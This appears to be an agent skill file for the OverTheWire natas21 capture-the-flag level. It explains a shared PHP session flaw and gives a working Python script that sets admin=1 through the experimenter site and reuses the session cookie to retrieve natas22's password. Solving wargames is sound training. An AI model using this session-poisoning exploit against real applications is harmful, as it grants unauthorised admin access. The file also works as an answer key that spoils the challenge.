---
name: natas-21
description: >-
  Use when solving OverTheWire natas21: given natas21 credentials, abuse the
  colocated natas21-experimenter site (shared PHP session) to set admin=1, carry
  that PHPSESSID to the main site, and print natas22's password.
---
# natas21

Solve OverTheWire **natas21** and print **natas22's** password.

## Weakness

The main natas21 site is colocated with `natas21-experimenter` and they share PHP
session storage (`$_SESSION` on the same server). The experimenter page copies
every submitted form field straight into `$_SESSION`, with no whitelist. So set
`admin=1` on the experimenter, then reuse that **same PHPSESSID** on the main
site: it loads the shared session, sees `admin == 1`, and `print_credentials()`
dumps natas22's password.

## Approach

1. POST `admin=1` (plus a `submit` field) to the experimenter and capture the
   `PHPSESSID` it issues in `Set-Cookie`.
2. Request the main site with that exact `PHPSESSID` cookie and read the
   `Password: <pw>` line. (The cookie is host-scoped, so it must be copied over
   by hand rather than relying on an automatic cookie jar.)

## Run

Inputs: natas21 username and password. On this setup the natas hosts are only
reachable from the user's desktop (machine x1c), so run the script there.

```bash
python3 solve.py <natas21_password>
```

`solve.py`:

```python
#!/usr/bin/env python3
import sys, re, urllib.request, urllib.parse, base64

PW = sys.argv[1] if len(sys.argv) > 1 else sys.exit("usage: solve.py <natas21_password>")
EXP  = 'http://natas21-experimenter.natas.labs.overthewire.org/index.php'
MAIN = 'http://natas21.natas.labs.overthewire.org/index.php'
AUTH = base64.b64encode(f'natas21:{PW}'.encode()).decode()

def send(url, data=None, cookie=None):
    r = urllib.request.Request(url, data=data)
    r.add_header('Authorization', 'Basic ' + AUTH)
    if cookie:
        r.add_header('Cookie', f'PHPSESSID={cookie}')
    for _ in range(4):                    # retry transient drops (IPS on path)
        try:
            resp = urllib.request.urlopen(r, timeout=15)
            return resp, resp.read().decode(errors='replace')
        except Exception:
            pass
    return None, ''

# 1) on the experimenter, set admin=1; capture the PHPSESSID it issues
resp, body = send(EXP, urllib.parse.urlencode({'admin': '1', 'submit': 'Update'}).encode())
sid = None
if resp:
    sc = resp.headers.get('Set-Cookie', '')
    m = re.search(r'PHPSESSID=([^;]+)', sc)
    sid = m.group(1) if m else None

# 2) reuse that exact session id on the main site
resp2, body2 = send(MAIN, cookie=sid)
m = re.search(r'Password:\s*([^\s<]+)', body2)
print(m.group(1) if m else 'NOT FOUND (sid=%s)' % sid)
```

## Verify

Confirm the recovered password authenticates to natas22 (expect HTTP 200):

```bash
curl -s -o /dev/null -w "%{http_code}\n" -u "natas22:<printed_password>" \
  http://natas22.natas.labs.overthewire.org/
```
